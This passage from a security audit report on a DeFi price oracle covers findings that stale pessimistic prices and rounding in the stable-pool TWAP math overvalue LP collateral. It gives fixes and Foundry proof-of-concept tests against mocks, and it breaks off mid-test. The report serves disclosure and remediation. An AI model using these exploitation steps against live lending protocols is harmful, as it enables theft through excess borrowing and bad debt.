[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-445](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L445)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
```
</details>

  - `_getFairReservesPricing()`

### Recommendation
Extract the sequencer status and grace-period validation into a shared internal helper, such as `_checkSequencerUpAndGracePeriodOver()`, and invoke it from both `getChainlinkPrice()` and `_getAdjustedPrice()`. Additionally, record the observation timestamp or day relative to the sequencer feed's latest recovery `startedAt` when storing daily lows. Before returning a cached price, verify that the stored low was recorded after the most recent sequencer recovery and that the grace period has elapsed. Require a successful post-grace `updatePrice()` call before pessimistic pricing resumes, ensuring all pricing modes respect the same sequencer safety window and preventing pre-outage observations from being reused as collateral prices immediately after recovery.

```solidity
function _checkSequencerUpAndGracePeriodOver() internal view {
  (, int256 sequencerAnswer, uint256 startedAt,,) = sequencerUptimeFeed.latestRoundData();
  if (sequencerAnswer == 1) {
    revert SequencerDown();
  }
  if (block.timestamp - startedAt < 3600) {
    revert GracePeriodNotOver();
  }
}

function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
  // Enforce sequencer checks before returning cached lows.
  _checkSequencerUpAndGracePeriodOver();

  uint256 day = currentDay();
  if (dailyUpdates[day] == 0) {
    day -= 1;
    if (dailyUpdates[day] == 0) {
      revert NoRecentPriceUpdates();
    }
  }
  // ... existing logic to compute adjustedPrice from dailyLow ...
}
```

### Proof-of-Concept
<details>
<summary>`test/poc/SequencerGracePoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {AbstractVeloVaultRelayer} from '@contracts/oracles/AbstractVeloVaultRelayer.sol';
import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {IPessimisticVeloLpOracle} from '@interfaces/external/IPessimisticVeloLpOracle.sol';
import {IVeloPool} from '@interfaces/external/IVeloPool.sol';
import {IChainlinkOracle} from '@interfaces/oracles/IChainlinkOracle.sol';

import {MockChainlinkFeed, MockVeloPool, PoCBase} from './PoC.t.sol';

/// @notice Minimal concrete instance of the in-repo Velo-vault relayer path.
/// @dev It uses AbstractVeloVaultRelayer's real getResultWithValidity() logic and
///      models a vault share that is backed 1:1 by the underlying Velodrome LP.
contract OneToOneVeloVaultRelayer is AbstractVeloVaultRelayer {
  constructor(IVeloPool _pool, IPessimisticVeloLpOracle _oracle)
    AbstractVeloVaultRelayer(_pool, _oracle, '1:1 Velo LP / USD')
  {}

  function _getPricePerFullShare() internal pure override returns (uint256 _pricePerFullShare) {
    return 1e18;
  }
}

contract SequencerGracePoC is PoCBase {
  address internal token0 = address(0x1000);
  address internal token1 = address(0x2000);

  function _mockSequencer(int256 answer, uint256 startedAt) internal {
    vm.clearMockedCalls();
    vm.mockCall(
      SEQUENCER_UPTIME_FEED,
      abi.encodeCall(IChainlinkOracle.latestRoundData, ()),
      abi.encode(uint256(1), answer, startedAt, startedAt, uint256(1))
    );
  }

  function test_pessimisticPriceBypassesSequencerRecoveryGracePeriod() public {
    // Normal pre-outage operation: both assets are $1, sequencer has been up
    // long enough, and the protocol operator records the current daily low.
    vm.warp(10 days);
    _mockSequencer(0, block.timestamp - 2 hours);

    MockVeloPool pool = _newMockPool(token0, token1, false, 1e18, 1e18);
    pool.setTotalSupply(1_000e18);
    pool.setConstantObservations(1_000e18, 1_000e18, POINTS + 1);

    MockChainlinkFeed feed0 = _newFeed(1e8);
    MockChainlinkFeed feed1 = _newFeed(1e8);
    PessimisticVeloSingleOracle oracle = _deployOracle(address(pool), address(feed0), address(feed1), POINTS);
    oracle.setOperator(address(this), true);
    oracle.updatePrice();

    uint256 preOutageDailyLow = oracle.dailyLow(oracle.currentDay());
    assertEq(preOutageDailyLow, 2e8); // $2 per LP token.

    // During the outage/recovery window, market prices have moved down 75%.
    // If the sequencer grace period had elapsed, the live LP price would be $0.50.
    feed0.set(25_000_000, block.timestamp);
    feed1.set(25_000_000, block.timestamp);
    uint256 postDropLivePrice = oracle.getCurrentPoolPrice(false);
    assertEq(postDropLivePrice, 50_000_000);

    // Now model Optimism just having recovered: Chainlink's recommended guard
    // makes all live Chainlink-backed pricing unsafe for the first hour.
    _mockSequencer(0, block.timestamp - 30 minutes);

    vm.expectRevert(PessimisticVeloSingleOracle.GracePeriodNotOver.selector);
    oracle.getCurrentPoolPrice(false);

    // Even an approved oracle operator cannot refresh the cached low to the
    // lower post-drop value while the Chainlink path is in the grace period.
    vm.expectRevert(PessimisticVeloSingleOracle.GracePeriodNotOver.selector);
    oracle.updatePrice();

    // Vulnerability: the pessimistic/cached path skips the sequencer grace check
    // entirely and still returns the stale pre-outage low, overvaluing collateral
    // by 4x compared with the current post-drop value.
    uint256 stalePessimisticPrice = oracle.getCurrentPoolPrice(true);
    assertEq(stalePessimisticPrice, preOutageDailyLow);
    assertEq(stalePessimisticPrice, postDropLivePrice * 4);

    // Concrete downstream effect through the repository's relayer flow:
    // AbstractVeloVaultRelayer consumes getCurrentPoolPrice(true) and reports
    // validity=true, so a collateral price update would publish the stale value.
    OneToOneVeloVaultRelayer relayer =
      new OneToOneVeloVaultRelayer(IVeloPool(address(pool)), IPessimisticVeloLpOracle(address(oracle)));
    (uint256 relayedPrice, bool valid) = relayer.getResultWithValidity();
    assertTrue(valid);
    assertEq(relayedPrice, stalePessimisticPrice * 1e10); // convert 8 decimals to WAD.
    assertEq(relayedPrice, postDropLivePrice * 1e10 * 4);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/SequencerGracePoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that live Chainlink-backed LP pricing and updatePrice() revert during the Optimism sequencer grace period, while getCurrentPoolPrice(true) still returns a stale pre-outage daily-low price. In the test, this stale pessimistic price overvalues collateral by 4x and is propagated by the in-repo AbstractVeloVaultRelayer with validity=true.

<a id="m-06-stale-pessimistic-operator-observations-can-overvalue-lp-collateral"></a>

## <span style="color:#eab308; font-weight:700;">M-06</span> Stale pessimistic operator observations can overvalue LP collateral

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
The pessimistic pricing path in `PessimisticVeloSingleOracle` can return stored daily lows from prior operator observations even when the oracle's own live fair-reserve calculation has moved lower. A downstream collateral system consuming this price before an approved operator refreshes the stored low may grant excess borrowing power, leaving positions undercollateralized once the next operator update records the declined price.

### Description
`_getAdjustedPrice()` returns the minimum of stored daily lows across the current and prior day (or three days when `useThreeDayLow` is enabled), falling back to yesterday when today has no update (`dailyUpdates[currentDay()] == 0`). These stored lows are refreshed only by `updatePrice()`, which is restricted to approved operator addresses. The function does not compute or cap against the oracle's own `_getFairReservesPricing()` result at query time.

When Chainlink feed prices or pool reserves decline between operator observations, `getCurrentPoolPrice(true)` and the vault pricing functions (`getCurrentVaultPriceV2(..., true)` and `getCurrentVaultPriceV3(..., true)`) continue to report the stale higher stored low until an approved operator calls `updatePrice()` to record the new fair-reserve price. Because `_updatePrice()` increments `dailyUpdates[currentDay()]` and stores `currentPrice` only when a privileged caller invokes it, any unprivileged borrower can observe public state and time debt-increasing actions after a real price decline but before the next operator refresh.

A downstream lending or stablecoin system that accepts the pessimistic price for collateral valuation and does not independently require a recent oracle update will overvalue LP or supported vault-share collateral during this window. Once an operator later records the lower price, the borrower's position may become immediately undercollateralized, and liquidation may not fully recover the borrowed amount if the collateral has declined further or liquidity is insufficient.

### Impact Explanation
The oracle can report an LP or vault-share price materially above the live fair-reserve price until an approved operator updates the stored low. In a collateral integration that accepts pessimistic pricing for debt increases, this grants excess borrowing power and can leave positions undercollateralized after the next operator observation records the lower price. The PoC demonstrates a 4x borrow-power discrepancy at 75% LTV when both Chainlink prices fall 75% between operator updates. The concrete loss depends on the downstream consumer's collateral parameters, liquidation behavior, and lack of independent freshness checks, so the realistic impact is meaningful but integration-limited rather than inherently protocol-wide from this contract alone.

### Likelihood Explanation
The stale read path is reachable through `getCurrentPoolPrice(true)` and vault pricing functions with pessimistic pricing enabled. An attacker does not need operator privileges or oracle manipulation: they can observe public `dailyUpdates` and `dailyLow` state and time borrowing after a real price decline between operator observations. Exploitation requires a prior higher stored low, a downstream market that consumes pessimistic pricing without its own recent-update requirement, and an operator update cadence that leaves a usable stale-observation window; frequent operator updates or consumer-side freshness gates substantially reduce likelihood.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:371-394](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L371-L394)

</summary>

```solidity
  function updatePrice() external {
    // don't let just anyone update deez prices
    if (!operator[msg.sender]) {
      revert NotOperator();
    }
    _updatePrice();
  }

  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }
```
</details>

  - `updatePrice()`
  - `_updatePrice()`
  - `dailyLow` mapping
  - `dailyUpdates` mapping

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:401-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L401-L428)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```
</details>

  - `_getAdjustedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-448](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L448)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = FixedPointMathLib.sqrt(reserve0 * reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision
```
</details>

  - `_getFairReservesPricing()`

### Recommendation
Store the timestamp of the latest successful `updatePrice()` call and make pessimistic pricing revert or return an invalidity signal when the observation is older than a configured maximum age. Downstream consumers that allow debt-increasing actions should require a recent oracle update before accepting the pessimistic price. The safest direct fix is to fail closed when the most recent update exceeds a freshness threshold, preventing stale prior-day lows from increasing borrow power after a current-day price decline.

```diff
+ mapping(uint256 => uint256) public dailyUpdateTimestamp;
+ uint256 public maxObservationAge = 24 hours;

  function _updatePrice() internal {
    uint256 currentPrice = _getFairReservesPricing(pool);
    uint256 day = currentDay();
    dailyUpdates[day] += 1;
+   dailyUpdateTimestamp[day] = block.timestamp;

    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }

  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 day = currentDay();

    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

+   // Revert if the most recent observation is stale
+   if (block.timestamp > dailyUpdateTimestamp[day] + maxObservationAge) {
+     revert StaleObservation();
+   }

    uint256 todaysLow = dailyLow[day];
    uint256 yesterdaysLow = dailyLow[day - 1];
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```

If using `min(storedLow, currentFairPrice)` as an additional cap, first confirm that the live fair-reserve path cannot be cheaply manipulated downward for the relevant pool configuration. This approach trades off the operator-gating benefit that limits caller-triggered downward manipulation, so a combined strategy may store the timestamp and allow short-term fallback to the capped live price only when the stored low is stale but not yet expired.

### Proof-of-Concept
<details>
<summary>`test/poc/PoC_StalePessimisticPrice.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {PoCBase, MockChainlinkFeed, MockVeloPool} from './PoC.t.sol';

/// @notice PoC for: pessimistic pricing can return stale observed lows above the live fair price.
contract PoC_StalePessimisticPrice is PoCBase {
  address internal constant OPERATOR = address(0x0A0B);
  address internal constant ATTACKER = address(0xB0B);
  address internal constant TOKEN0 = address(0xA11CE);
  address internal constant TOKEN1 = address(0xBEEF);

  function test_stalePessimisticPriceOvervaluesCollateralUntilOperatorUpdates() public {
    // Start mid-day so the initial operator observation and the later market move are in the same oracle day.
    vm.warp(10 days + 8 hours);
    _mockSequencerUp();

    // Volatile 18-dec LP with 1 token0 + 1 token1 and both tokens initially priced at $1.
    MockVeloPool pool = _newMockPool(TOKEN0, TOKEN1, false, 1e18, 1e18);
    pool.setConstantObservations(1e18, 1e18, POINTS + 1);
    MockChainlinkFeed feed0 = _newFeed(100_000_000); // $1.00, 8 decimals
    MockChainlinkFeed feed1 = _newFeed(100_000_000); // $1.00, 8 decimals

    PessimisticVeloSingleOracle oracle = _deployOracle(address(pool), address(feed0), address(feed1), POINTS);
    oracle.setOperator(OPERATOR, true);

    // The approved operator records the current daily low. With these reserves/feed prices, the LP is worth $2.
    vm.prank(OPERATOR);
    oracle.updatePrice();
    uint256 storedInitialLow = oracle.getCurrentPoolPrice(true);
    uint256 liveInitialFairPrice = oracle.getCurrentPoolPrice(false);
    assertEq(storedInitialLow, liveInitialFairPrice);
    assertEq(storedInitialLow, 200_000_000);

    // Later the same day, both live Chainlink prices fall 75%, but no approved operator has called updatePrice yet.
    vm.warp(10 days + 12 hours);
    _mockSequencerUp();
    feed0.set(25_000_000, block.timestamp); // $0.25
    feed1.set(25_000_000, block.timestamp); // $0.25

    // A borrower/attacker cannot refresh the pessimistic low downward themselves.
    vm.expectRevert(PessimisticVeloSingleOracle.NotOperator.selector);
    vm.prank(ATTACKER);
    oracle.updatePrice();

    uint256 liveFairPriceAfterDrop = oracle.getCurrentPoolPrice(false);

    // But the borrower-facing pessimistic path is public and still returns the stale observed low.
    vm.prank(ATTACKER);
    uint256 stalePessimisticPrice = oracle.getCurrentPoolPrice(true);

    assertEq(liveFairPriceAfterDrop, 50_000_000);
    assertEq(stalePessimisticPrice, storedInitialLow);
    assertGt(stalePessimisticPrice, liveFairPriceAfterDrop);

    // Concrete downstream impact: a 75% LTV market accepting the pessimistic price grants 4x the correct borrow power.
    uint256 borrowPowerFromStalePrice = (stalePessimisticPrice * 75) / 100;
    uint256 borrowPowerFromLiveFairPrice = (liveFairPriceAfterDrop * 75) / 100;
    assertEq(borrowPowerFromStalePrice, borrowPowerFromLiveFairPrice * 4);

    emit log_named_uint('stale pessimistic LP price', stalePessimisticPrice);
    emit log_named_uint('live fair LP price', liveFairPriceAfterDrop);
    emit log_named_uint('excess borrow power at 75% LTV', borrowPowerFromStalePrice - borrowPowerFromLiveFairPrice);

    // Once the real operator finally updates, the same pessimistic path drops to the live fair value.
    vm.prank(OPERATOR);
    oracle.updatePrice();
    assertEq(oracle.getCurrentPoolPrice(true), liveFairPriceAfterDrop);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/PoC_StalePessimisticPrice.t.sol -vvv`

**Impact:**

The PoC passes and shows the pessimistic read path returning a stale LP price of 200000000 while the live fair-reserve price is 50000000. A downstream 75% LTV integration would grant 4x the correct borrow power until an approved operator updates the stored low.

<a id="m-07-stable-twap-derivative-quantization-overvalues-one-feed-stable-pools"></a>

## <span style="color:#eab308; font-weight:700;">M-07</span> Stable TWAP derivative quantization overvalues one-feed stable pools

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
Stable Velodrome pools configured with only one Chainlink feed derive the missing token's price from TWAP reserves using a marginal-price calculation that quantizes intermediate derivatives. When TWAP average reserves are dust-sized, the derivative ratio collapses to distorted integer values, causing the oracle to materially overvalue LP tokens and vault shares backed by those LP tokens.

### Description
`PessimisticVeloSingleOracle` supports stable Velodrome pools where only one token has a Chainlink feed. For these pools, `getTokenPrices()` derives the other token's USD price by calling `getTwapPrice()`, which computes a marginal stable-pool quote from TWAP-averaged reserves using `_getMarginalAmountOut()` at `PessimisticVeloSingleOracle.sol:455-478`.

The stable-pool marginal price is computed from the derivative ratio at `PessimisticVeloSingleOracle.sol:517-520`:

```solidity
function _stableDerivative(uint256 x0, uint256 y) internal pure returns (uint256 derivative) {
  derivative = 3 * FixedPointMathLib.mulWadDown(x0, FixedPointMathLib.mulWadDown(y, y))
    + FixedPointMathLib.mulWadDown(FixedPointMathLib.mulWadDown(x0, x0), x0);
}
```

This derivative should be scale-invariant: proportionally reducing both reserves should not alter the no-slippage exchange rate. However, `mulWadDown()` floors each intermediate product before the next multiplication. When TWAP average reserves are very small (e.g., `reserve0 = 1,172,791,859,646 wei`, `reserve1 = 802,749,729,068 wei`), the terms `mulWadDown(y, y)` and `mulWadDown(x0, x0)` round to tiny integers. The derivative ratio then collapses to distorted values such as `1 / 3`, even though the exact stable marginal price remains near parity (approximately `1.013 token0` per `1 token1`).

At `PessimisticVeloSingleOracle.sol:349-363`, `getTokenPrices()` inverts the understated TWAP quote to derive the missing token's price:

```solidity
price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
```

Because the TWAP quote is rounded down to about `0.003333e18` instead of `0.01013e18`, the derived token price is inflated to roughly `$3.00` instead of `$0.987`. When current reserves are restored after the manipulated TWAP window, `_getFairReservesPricing()` values the LP token using the inflated token price and the restored liquidity, overvaluing the LP by more than 50%.

The oracle does not enforce a minimum TWAP average reserve or liquidity threshold, and the premature rounding in `_stableDerivative()` makes the derivative ratio depend on absolute reserve scale rather than only the reserve ratio.

### Impact Explanation
Configured stable Velodrome pools with only one Chainlink feed can have their LP tokens materially overvalued when TWAP reserves are dust-sized. The verified proof-of-concept shows the missing-feed token priced at $3.00 instead of approximately $0.987, propagating into an LP price overstatement exceeding 50%. Borrowers can deposit the overvalued LP tokens or Yearn vault shares backed by those tokens as collateral and mint excess debt, leaving bad debt for lending or stablecoin systems. The inverse direction can also underprice collateral, enabling unfair liquidations or revert-inducing zero quotes.

### Likelihood Explanation
The arithmetic flaw is reachable for any supported one-feed stable pool, but a realistic exploit requires the attacker to control or remove almost all pool liquidity across the TWAP observation window to drive average reserves down to dust, then restore liquidity before the price read. The in-repository Velo vault relayer uses pessimistic pricing, so abusing the recorded daily low also requires that an approved updater records the inflated value and no honest lower value supersedes it.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-346](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L346)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
  }
```
</details>

  - `getTwapPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:349-363](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L349-L363)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:455-478](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L455-L478)

</summary>

```solidity
  function _getMarginalAmountOut(
    address _token,
    uint256 _amountIn,
    uint256 _reserve0,
    uint256 _reserve1
  ) internal view returns (uint256 amountOut) {
    bool tokenInIsToken0 = _token == token0;

    if (stable) {
      uint256 normalizedReserve0 = (_reserve0 * DECIMALS) / decimals0;
      uint256 normalizedReserve1 = (_reserve1 * DECIMALS) / decimals1;
      (uint256 reserveA, uint256 reserveB) =
        tokenInIsToken0 ? (normalizedReserve0, normalizedReserve1) : (normalizedReserve1, normalizedReserve0);
      uint256 normalizedAmountIn = (_amountIn * DECIMALS) / (tokenInIsToken0 ? decimals0 : decimals1);
      uint256 normalizedAmountOut = FixedPointMathLib.mulDivDown(
        normalizedAmountIn, _stableDerivative(reserveB, reserveA), _stableDerivative(reserveA, reserveB)
      );

      amountOut = (normalizedAmountOut * (tokenInIsToken0 ? decimals1 : decimals0)) / DECIMALS;
    } else {
      (uint256 reserveA, uint256 reserveB) = tokenInIsToken0 ? (_reserve0, _reserve1) : (_reserve1, _reserve0);
      amountOut = FixedPointMathLib.mulDivDown(_amountIn, reserveB, reserveA);
    }
  }
```
</details>

  - `_getMarginalAmountOut()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:517-520](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L517-L520)

</summary>

```solidity
  function _stableDerivative(uint256 x0, uint256 y) internal pure returns (uint256 derivative) {
    derivative = 3 * FixedPointMathLib.mulWadDown(x0, FixedPointMathLib.mulWadDown(y, y))
      + FixedPointMathLib.mulWadDown(FixedPointMathLib.mulWadDown(x0, x0), x0);
  }
```
</details>

  - `_stableDerivative()`

<details>
<summary>

[src/libraries/FixedPointMathLib.sol:36-45](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/FixedPointMathLib.sol#L36-L45)

</summary>

```solidity
  function mulDivDown(uint256 x, uint256 y, uint256 denominator) internal pure returns (uint256 z) {
    /// @solidity memory-safe-assembly
    assembly {
      // Equivalent to require(denominator != 0 && (y == 0 || x <= type(uint256).max / y))
      if iszero(mul(denominator, iszero(mul(y, gt(x, div(MAX_UINT256, y)))))) { revert(0, 0) }

      // Divide x * y by the denominator.
      z := div(mul(x, y), denominator)
    }
  }
```
</details>

  - `mulDivDown()`
  - `mulWadDown()`

### Recommendation
Compute the stable marginal derivative ratio with full-precision arithmetic and round only once at the final `amountOut` calculation. A clean implementation computes:

```solidity
amountOut = (amountIn * (3 * reserveB * reserveA^2 + reserveB^3)) / (reserveA^3 + 3 * reserveA * reserveB^2)
```

using `mulDivDown()` with the full numerator and denominator, or by first scaling both reserves by a common factor large enough to keep the derivative terms well above rounding thresholds before forming the ratio. This preserves scale-invariance and prevents the derivative ratio from collapsing to distorted integer values.

Additionally, enforce a minimum TWAP average reserve or minimum pool liquidity threshold for one-feed stable pools. Consider requiring Chainlink feeds for both tokens when stable-pool TWAP reserves fall below a safe precision threshold, ensuring the oracle does not accept pools where the derivative computation may quantize.

### Proof-of-Concept
<details>
<summary>`test/poc/StableDerivativeQuantizationPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {PoCBase, MockChainlinkFeed, MockVeloPool} from './PoC.t.sol';

/// @notice Small extension of the provided PoC mock so the test can model the
/// attacker restoring current liquidity after the low-liquidity TWAP window has
/// already been written to Velodrome observations.
contract AdjustableMockVeloPool is MockVeloPool {
  constructor(address t0, address t1, bool stable_, uint256 dec0, uint256 dec1)
    MockVeloPool(t0, t1, stable_, dec0, dec1)
  {}

  function setReservesOnly(uint256 _reserve0, uint256 _reserve1) external {
    reserve0 = _reserve0;
    reserve1 = _reserve1;
  }
}

contract StableDerivativeQuantizationPoC is PoCBase {
  address internal constant TOKEN0_WITHOUT_FEED = address(0x1000);
  address internal constant TOKEN1_WITH_FEED = address(0x2000);

  uint256 internal constant DUST_RESERVE0 = 1_172_791_859_646;
  uint256 internal constant DUST_RESERVE1 = 802_749_729_068;
  uint256 internal constant CURRENT_LIQUIDITY_SCALE = 1_000_000;
  uint256 internal constant TWAP_AMOUNT_IN = 1e16; // getTokenPrices() uses 0.01 token1 for 18-dec tokens

  function test_stableOneFeedPoolDerivativeQuantizationOvervaluesCollateral() public {
    _mockSequencerUp();

    AdjustableMockVeloPool pool =
      new AdjustableMockVeloPool(TOKEN0_WITHOUT_FEED, TOKEN1_WITH_FEED, true, 1e18, 1e18);

    // Realistic attacker-controlled precondition: for the four 30-minute TWAP
    // windows, the stable pool's average reserves are dust-sized because almost
    // all liquidity was removed. These are the reserve values from the verified
    // finding.
    pool.setConstantObservations(DUST_RESERVE0, DUST_RESERVE1, POINTS + 1);

    MockChainlinkFeed token1UsdFeed = _newFeed(1e8); // token1 is worth $1.00 and token0 has no feed
    PessimisticVeloSingleOracle vulnerableOracle =
      _deployOracle(address(pool), address(0), address(token1UsdFeed), POINTS);

    uint256 vulnerableQuote = vulnerableOracle.getTwapPrice(TOKEN1_WITH_FEED, TWAP_AMOUNT_IN);
    uint256 exactQuote = _exactStableMarginalOutToken1ToToken0(DUST_RESERVE0, DUST_RESERVE1, TWAP_AMOUNT_IN);

    // The exact stable-curve marginal quote is about 0.010132 token0 for 0.01
    // token1. The oracle's WAD-rounded derivative collapses the derivative ratio
    // to 1/3 and quotes only 0.003333 token0.
    assertEq(vulnerableQuote, 3_333_333_333_333_333);
    assertEq(exactQuote, 10_132_308_751_155_709);
    assertLt(vulnerableQuote, exactQuote / 3);

    (uint256 vulnerableToken0Price, uint256 token1Price) = vulnerableOracle.getTokenPrices();
    uint256 correctToken0Price = (token1Price * 1e18) / (exactQuote * 100);

    // getTokenPrices() inverts the understated TWAP quote, so the missing-feed
    // token is valued at $3.00 instead of about $0.987.
    assertEq(token1Price, 1e8);
    assertEq(vulnerableToken0Price, 300_000_000);
    assertEq(correctToken0Price, 98_694_189);
    assertGt(vulnerableToken0Price, correctToken0Price * 3);

    // After the manipulated observation window, the attacker can restore current
